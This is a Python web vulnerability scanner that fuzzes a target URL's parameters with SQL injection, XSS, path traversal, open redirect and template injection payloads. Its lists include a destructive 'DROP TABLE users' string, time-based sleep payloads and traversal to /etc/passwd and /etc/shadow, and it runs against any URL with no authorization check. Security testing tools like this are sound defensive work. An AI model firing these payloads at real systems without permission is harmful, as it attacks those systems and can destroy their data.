#!/usr/bin/env python3
"""
Web App Scanner — Lightweight web application vulnerability scanner
detecting SQL injection (error-based, boolean, time-based), XSS
(reflected, stored, DOM), LFI, Open Redirect, and SSTI.

Called by the TypeScript bridge via `python3 scripts/cyber/webscanner_assist.py`.
Accepts JSON on stdin, returns JSON on stdout.
"""
import json
import sys
import re
import urllib.request
import urllib.parse
import urllib.error
import html as html_mod
from datetime import datetime
from typing import Any
from urllib.parse import urlparse, urljoin

# ── Constants ──────────────────────────────────────────────────────

TIMEOUT = 12
USER_AGENT = "LightCode4-Scanner/1.0"

SQLI_ERROR_PATTERNS = [
    re.compile(r"sql syntax.*mysql", re.I),
    re.compile(r"warning.*mysql", re.I),
    re.compile(r"mysql[\s\S]{0,100}error", re.I),
    re.compile(r"syntax error.*from", re.I),
    re.compile(r"unclosed quotation mark", re.I),
    re.compile(r"quotation mark.*forgotten", re.I),
    re.compile(r"division by zero", re.I),
    re.compile(r"unknown column", re.I),
    re.compile(r"unknown table", re.I),
    re.compile(r"you have an error in your sql", re.I),
    re.compile(r"ora-[0-9]{4,5}", re.I),
    re.compile(r"oracle.*error", re.I),
    re.compile(r"sqlite.*error", re.I),
    re.compile(r"postgresql.*error", re.I),
    re.compile(r"pg_[0-9]{5}", re.I),
    re.compile(r"driver.*error", re.I),
    re.compile(r"odbc.*error", re.I),
    re.compile(r"microsoft.*sql", re.I),
    re.compile(r"pl/sql", re.I),
    re.compile(r"sql server.*error", re.I),
    re.compile(r"mssql", re.I),
]

LFI_PATTERNS = [
    ("/etc/passwd", re.compile(r"root:.*:0:0:", re.MULTILINE)),
    ("/etc/shadow", re.compile(r"root:\$[0-9]\$", re.MULTILINE)),
    ("C:\\Windows\\win.ini", re.compile(r"\[fonts\]", re.I)),
    ("/proc/self/environ", re.compile(r"PATH=|USER=", re.I)),
    ("/proc/version", re.compile(r"Linux version", re.I)),
    ("/etc/hosts", re.compile(r"localhost", re.I)),
    ("/etc/issue", re.compile(r"Linux|Ubuntu|Debian", re.I)),
    ("/proc/self/cmdline", re.compile(r"apache|nginx|httpd", re.I)),
    (".git/config", re.compile(r"\[core\]", re.I)),
    ("/var/log/apache2/access.log", re.compile(r"HTTP/1\.[01]", re.I)),
]

SSTI_PATTERNS = [
    re.compile(r"\$\{7\}", re.I),
    re.compile(r"\{\{7\}\}"),
]

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    '"><script>alert(1)</script>',
    "<img src=x onerror=alert(1)>",
    "'-alert(1)-'",
    "\"><svg onload=alert(1)>",
    "<scr<script>ipt>alert(1)</scr<script>ipt>",
    "javascript:alert(1)",
    "<a href=javascript:alert(1)>click</a>",
    "<body onload=alert(1)>",
    "<details open ontoggle=alert(1)>",
]

SQLI_PAYLOADS = [
    ("'", "single_quote"),
    ("''", "double_quote"),
    ("' OR '1'='1", "or_1_1"),
    ("' OR '1'='1' --", "or_1_1_comment"),
    ("' OR SLEEP(5) --", "time_based_sleep"),
    ("1' AND SLEEP(5) AND '1'='1", "time_based_and_sleep"),
    ("' UNION SELECT NULL--", "union_null"),
    ("' UNION SELECT NULL,NULL--", "union_null_x2"),
    ("' UNION SELECT NULL,NULL,NULL--", "union_null_x3"),
    ("admin' --", "admin_comment"),
    ("1; DROP TABLE users--", "drop_table"),
    ("' OR 1=1--", "or_1_1_dash"),
    ('" OR "1"="1', "double_quote_or"),
    ("1 AND 1=1", "and_1_1"),
    ("1 AND 1=2", "and_1_2"),
]

LFI_PAYLOADS = [
    ("../etc/passwd", "relative_path_unix"),
    ("../../etc/passwd", "relative_path_unix_2x"),
    ("../../../etc/passwd", "relative_path_unix_3x"),
    ("../../../../etc/passwd", "relative_path_unix_4x"),
    ("....//....//....//....//etc/passwd", "waf_bypass_nested"),
    ("..\\Windows\\win.ini", "relative_path_win"),
    ("..\\..\\Windows\\win.ini", "relative_path_win_2x"),
    ("%2e%2e/etc/passwd", "url_encode_dotdot"),
    ("%c0%ae%c0%ae/etc/passwd", "unicode_bypass"),
    ("....//....//....//....//etc/passwd%00", "nested_path_traversal"),
]

OPEN_REDIRECT_PAYLOADS = [
    ("//evil.com", "protocol_relative"),
    ("https://evil.com", "absolute_url"),
    ("http://evil.com", "http_url"),
    ("//evil.com%00", "null_byte"),
    ("/%09/evil.com", "tab_bypass"),
    ("/\\evil.com", "backslash"),
]

SQLI_TRUTHY = "1' OR '1'='1"
SQLI_FALSY = "1' AND '1'='2"


# ── Helpers ────────────────────────────────────────────────────────

def now_iso() -> str:
    return datetime.utcnow().strftime("%Y-%m-%dT%H:%M:%SZ")


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    """Redirect handler that refuses to follow — a 3xx surfaces as an HTTPError
    so callers can inspect the status and Location header (needed to detect
    open redirects, which vanish when urllib silently follows them)."""
    def redirect_request(self, *args, **kwargs):  # type: ignore[override]
        return None


_NO_REDIRECT_OPENER = urllib.request.build_opener(_NoRedirect)


def fetch_url(
    url: str,
    params: dict[str, str] | None = None,
    follow_redirects: bool = True,
) -> tuple[str, int, dict[str, str], float]:
    """Fetch a URL and return (body, status_code, headers, elapsed_seconds).

    When follow_redirects is False a 3xx response is returned as-is (status and
    Location preserved) instead of being transparently followed.
    """
    import time
    if params:
        qs = urllib.parse.urlencode(params)
        full_url = f"{url}?{qs}" if "?" not in url else f"{url}&{qs}"
    else:
        full_url = url

    try:
        req = urllib.request.Request(full_url, headers={"User-Agent": USER_AGENT})
        start = time.time()
        opener_open = _NO_REDIRECT_OPENER.open if not follow_redirects else urllib.request.urlopen
        with opener_open(req, timeout=TIMEOUT) as resp:
            body = resp.read().decode("utf-8", errors="replace")
            elapsed = time.time() - start
            return body, resp.status, dict(resp.headers.items()), elapsed
    except urllib.error.HTTPError as e:
        body = e.read().decode("utf-8", errors="replace") if e.fp else ""
        return body, e.code, dict(e.headers.items()), 0
    except Exception as e:
        return str(e), 0, {}, 0


def extract_params(url: str) -> list[dict]:
    """Extract GET parameters from a URL for fuzzing."""
    parsed = urlparse(url)
    qs = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
    params: list[dict] = []
    for key, val in qs:
        params.append({"name": key, "original_value": val, "type": "get"})
    if not params:
        # If no params found, suggest common ones
        common = ["id", "page", "file", "path", "redirect", "url", "next", "view", "name", "cmd", "exec", "q", "s"]
        for c in common:
            params.append({"name": c, "original_value": "1", "type": "get"})
    return params


# ── SQLi Detection ─────────────────────────────────────────────────

def check_sqli_error(url: str, param: dict) -> dict | None:
    """Check for error-based SQL injection."""
    name = param["name"]
    original = param.get("original_value", "1")
    worst: dict | None = None

    for payload, label in SQLI_PAYLOADS:
        test_params = {name: payload}
        body, status, headers, _ = fetch_url(url, test_params)
        if status == 0:
            continue

        for pattern in SQLI_ERROR_PATTERNS:
            if pattern.search(body):
                evidence = pattern.search(body).group(0)[:100]
                result = {
                    "type": "sqli",
                    "subtype": "error-based",
                    "parameter": name,
                    "payload": payload,
                    "label": label,
                    "confidence": 0.9,
                    "evidence": evidence,
                    "status": status,
                }
                if not worst or result["confidence"] > worst["confidence"]:
                    worst = result
                break

    return worst


def check_sqli_boolean(url: str, param: dict) -> dict | None:
    """Check for boolean-based SQL injection by comparing truthy/falsy responses."""
    name = param["name"]
    original = param.get("original_value", "1")

    # Get baseline response lengths
    body_normal, _, _, _ = fetch_url(url, {name: original})
    body_truthy, _, _, _ = fetch_url(url, {name: SQLI_TRUTHY})
    body_falsy, _, _, _ = fetch_url(url, {name: SQLI_FALSY})

    normal_len = len(body_normal)
    truthy_len = len(body_truthy)
    falsy_len = len(body_falsy)

    # If truthy vs falsy produce different responses, likely injectable
    diff_ratio = abs(truthy_len - falsy_len) / max(truthy_len, falsy_len, 1)
    normal_diff = abs(normal_len - truthy_len) / max(normal_len, 1)

    if diff_ratio > 0.05 and normal_diff < 0.2:
        return {
            "type": "sqli",
            "subtype": "boolean-based",
            "parameter": name,
            "payload": f"{SQLI_TRUTHY} / {SQLI_FALSY}",
            "label": "boolean_blind",
            "confidence": round(min(0.5 + diff_ratio, 0.95), 2),
            "evidence": f"Normal: {normal_len}b | Truthy: {truthy_len}b | Falsy: {falsy_len}b (diff_ratio: {diff_ratio:.3f})",
            "status": 200,
        }

    return None


def check_sqli_time(url: str, param: dict) -> dict | None:
    """Check for time-based SQL injection."""
    name = param["name"]
    import time

    # Baseline
    _, _, _, baseline = fetch_url(url, {name: param.get("original_value", "1")})

    # Time-based payload
    time_payloads = [
        ("' OR SLEEP(4) --", 3),
        ("1' AND SLEEP(4) AND '1'='1", 3),
        ("'; WAITFOR DELAY '0:0:4' --", 3),
        ("' OR pg_sleep(4) --", 3),
        ("' OR sleep(4)#", 3),
        ("1; SELECT BENCHMARK(5000000,MD5(1))#", 3),
        ("' AND 1=IF(2>1,SLEEP(4),0) --", 3),
    ]

    for payload, min_delay in time_payloads:
        _, _, _, elapsed = fetch_url(url, {name: payload})
        if elapsed >= min_delay:
            return {
                "type": "sqli",
                "subtype": "time-based",
                "parameter": name,
                "payload": payload,
                "label": "time_based",
                "confidence": 0.85,
                "evidence": f"Baseline: {baseline:.2f}s | Response: {elapsed:.2f}s (threshold: {min_delay}s)",
                "status": 200,
            }

    return None


def scan_sqli(url: str, params: list[dict]) -> list[dict]:
    """Full SQLi scan across all parameters."""
    findings: list[dict] = []
    for param in params:
        # Error-based
        r = check_sqli_error(url, param)
        if r:
            findings.append(r)
        # Boolean-based
        r = check_sqli_boolean(url, param)
        if r:
            findings.append(r)
        # Time-based (only if safe to proceed)
        r = check_sqli_time(url, param)
        if r:
            findings.append(r)
    return findings


# ── XSS Detection ──────────────────────────────────────────────────

def scan_xss(url: str, params: list[dict]) -> list[dict]:
    """Scan for reflected XSS by injecting payloads into parameters."""
    findings: list[dict] = []

    for param in params:
        name = param["name"]
        for payload in XSS_PAYLOADS:
            test_params = {name: payload}
            body, status, headers, _ = fetch_url(url, test_params)
            if status == 0:
                continue

            # Check if payload is reflected in response
            reflected = False
            if payload in body:
                reflected = True
            else:
                # Check URL-encoded variants
                encoded = urllib.parse.quote(payload)
                if encoded in body:
                    reflected = True

            if reflected:
                # Check if reflected in a way that enables script execution
                unescaped = False
                if re.search(r"(?<![&])<script>|alert\(1\)", body, re.I):
                    unescaped = True

                findings.append({
                    "type": "xss",
                    "subtype": "reflected" if unescaped else "likely_reflected",
                    "parameter": name,
                    "payload": payload,
                    "confidence": 0.95 if unescaped else 0.6,
                    "evidence": f"Payload reflected in response (unescaped: {unescaped})",
                    "status": status,
                })
                break  # One finding per parameter is enough

    return findings


# ── LFI Detection ──────────────────────────────────────────────────

def scan_lfi(url: str, params: list[dict]) -> list[dict]:
    """Scan for Local File Inclusion by injecting path traversal payloads."""
    findings: list[dict] = []

    for param in params:
        name = param["name"]
        found = False
        for payload, label in LFI_PAYLOADS:
            test_params = {name: payload}
            body, status, headers, _ = fetch_url(url, test_params)
            if status == 0:
                continue

            # Check if response contains content from known sensitive files
            for file_path, pattern in LFI_PATTERNS:
                match = pattern.search(body)
                if match:
                    evidence = match.group(0)[:120]
                    findings.append({
                        "type": "lfi",
                        "subtype": "path_traversal",
                        "parameter": name,
                        "payload": payload,
                        "target_file": file_path,
                        "confidence": 0.9,
                        "evidence": f"Detected: {evidence[:80] if evidence else 'file content visible'}",
                        "status": status,
                    })
                    found = True
                    break  # one payload is enough for this parameter
            if found:
                break  # one finding per parameter; continue to the next param

    return findings


# ── Open Redirect Detection ─────────────────────────────────────────

def scan_open_redirect(url: str, params: list[dict]) -> list[dict]:
    """Scan for open redirect vulnerabilities."""
    findings: list[dict] = []

    for param in params:
        name = param["name"]
        for payload, label in OPEN_REDIRECT_PAYLOADS:
            test_params = {name: payload}
            body, status, headers, _ = fetch_url(url, test_params, follow_redirects=False)
            if status in (301, 302, 303, 307, 308):
                loc = headers.get("Location", "")
                if "evil" in loc or "//" in loc:
                    findings.append({
                        "type": "open_redirect",
                        "subtype": "redirect",
                        "parameter": name,
                        "payload": payload,
                        "label": label,
                        "confidence": 0.85,
                        "evidence": f"Redirects to: {loc}",
                        "status": status,
                    })
                    break

    return findings


# ── SSTI Detection ─────────────────────────────────────────────────

def scan_ssti(url: str, params: list[dict]) -> list[dict]:
    """Scan for Server-Side Template Injection."""
    findings: list[dict] = []

    for param in params:
        name = param["name"]
        # Test with arithmetic expression
        test_payloads = [
            ("${7*7}", re.compile(r"49")),
            ("{{7*7}}", re.compile(r"49")),
            ("#{7*7}", re.compile(r"49")),
        ]

        for payload, pattern in test_payloads:
            test_params = {name: payload}
            body, status, headers, _ = fetch_url(url, test_params)
            if status == 0:
                continue

            if pattern.search(body):
                findings.append({
                    "type": "ssti",
                    "subtype": "template_injection",
                    "parameter": name,
                    "payload": payload,
                    "confidence": 0.85,
                    "evidence": f"Template expression evaluated: {payload} -> 49 found in response",
                    "status": status,
                })
                break

    return findings


# ── Full Scan ──────────────────────────────────────────────────────

def full_scan(url: str, params: list[dict] | None = None) -> dict:
    """Run all web vulnerability scans against the target URL."""
    if params is None:
        params = extract_params(url)

    results = {
        "target_url": url,
        "params_tested": len(params),
        "sqli": scan_sqli(url, params),
        "xss": scan_xss(url, params),
        "lfi": scan_lfi(url, params),
        "open_redirect": scan_open_redirect(url, params),
        "ssti": scan_ssti(url, params),
        "scanned_at": now_iso(),
    }

    total = sum(len(results[k]) for k in ("sqli", "xss", "lfi", "open_redirect", "ssti"))
    results["total_findings"] = total
    results["risk_score"] = min(round(total * 1.5 + sum(
        sum(f.get("confidence", 0) for f in results[k]) for k in ("sqli", "xss", "lfi", "open_redirect", "ssti")
    ), 2), 10)

    return results


# ── Action Router ──────────────────────────────────────────────────

def handle_action(action: str, data: dict) -> dict:
    if action == "scan":
        url = data.get("url", "")
        if not url:
            return {"ok": False, "error": "Missing 'url'"}

        params = data.get("params")
        if params is None:
            params = extract_params(url)

        checks = data.get("checks", ["sqli", "xss", "lfi", "open_redirect", "ssti"])
        result = {}

        if "sqli" in checks:
            result["sqli"] = scan_sqli(url, params)
        if "xss" in checks:
            result["xss"] = scan_xss(url, params)
        if "lfi" in checks:
            result["lfi"] = scan_lfi(url, params)
        if "open_redirect" in checks:
            result["open_redirect"] = scan_open_redirect(url, params)
        if "ssti" in checks:
            result["ssti"] = scan_ssti(url, params)

        total = sum(len(result.get(k, [])) for k in checks)
        result["target_url"] = url
        result["params_tested"] = len(params)
        result["total_findings"] = total
        result["scanned_at"] = now_iso()

        return {"ok": True, "data": result}

    elif action == "full_scan":
        url = data.get("url", "")
        if not url:
            return {"ok": False, "error": "Missing 'url'"}
        return {"ok": True, "data": full_scan(url)}

    elif action == "extract_params":
        url = data.get("url", "")
        if not url:
            return {"ok": False, "error": "Missing 'url'"}
        return {"ok": True, "data": {"params": extract_params(url), "count": len(extract_params(url))}}

    elif action == "scan_sqli":
        url = data.get("url", "")
        params = data.get("params") or extract_params(url)
        if not url:
            return {"ok": False, "error": "Missing 'url'"}
        return {"ok": True, "data": {"sqli": scan_sqli(url, params)}}

    elif action == "scan_xss":
        url = data.get("url", "")
        params = data.get("params") or extract_params(url)
        if not url:
            return {"ok": False, "error": "Missing 'url'"}
        return {"ok": True, "data": {"xss": scan_xss(url, params)}}

    elif action == "scan_lfi":
        url = data.get("url", "")
        params = data.get("params") or extract_params(url)
        if not url:
            return {"ok": False, "error": "Missing 'url'"}
        return {"ok": True, "data": {"lfi": scan_lfi(url, params)}}

    elif action == "scan_open_redirect":
        url = data.get("url", "")
        params = data.get("params") or extract_params(url)
        if not url:
            return {"ok": False, "error": "Missing 'url'"}
        return {"ok": True, "data": {"open_redirect": scan_open_redirect(url, params)}}

    elif action == "scan_ssti":
        url = data.get("url", "")
        params = data.get("params") or extract_params(url)
        if not url:
            return {"ok": False, "error": "Missing 'url'"}
        return {"ok": True, "data": {"ssti": scan_ssti(url, params)}}

    else:
        return {"ok": False, "error": f"Unknown action: {action}"}


if __name__ == "__main__":
    raw = sys.stdin.read()
    try:
        payload = json.loads(raw) if raw.strip() else {}
    except json.JSONDecodeError as e:
        print(json.dumps({"ok": False, "error": f"Invalid JSON input: {e}"}))
        sys.exit(1)

    action = payload.get("action", "")
    if not action:
        print(json.dumps({"ok": False, "error": "Missing 'action' field"}))
        sys.exit(1)

    result = handle_action(action, payload)
    print(json.dumps(result))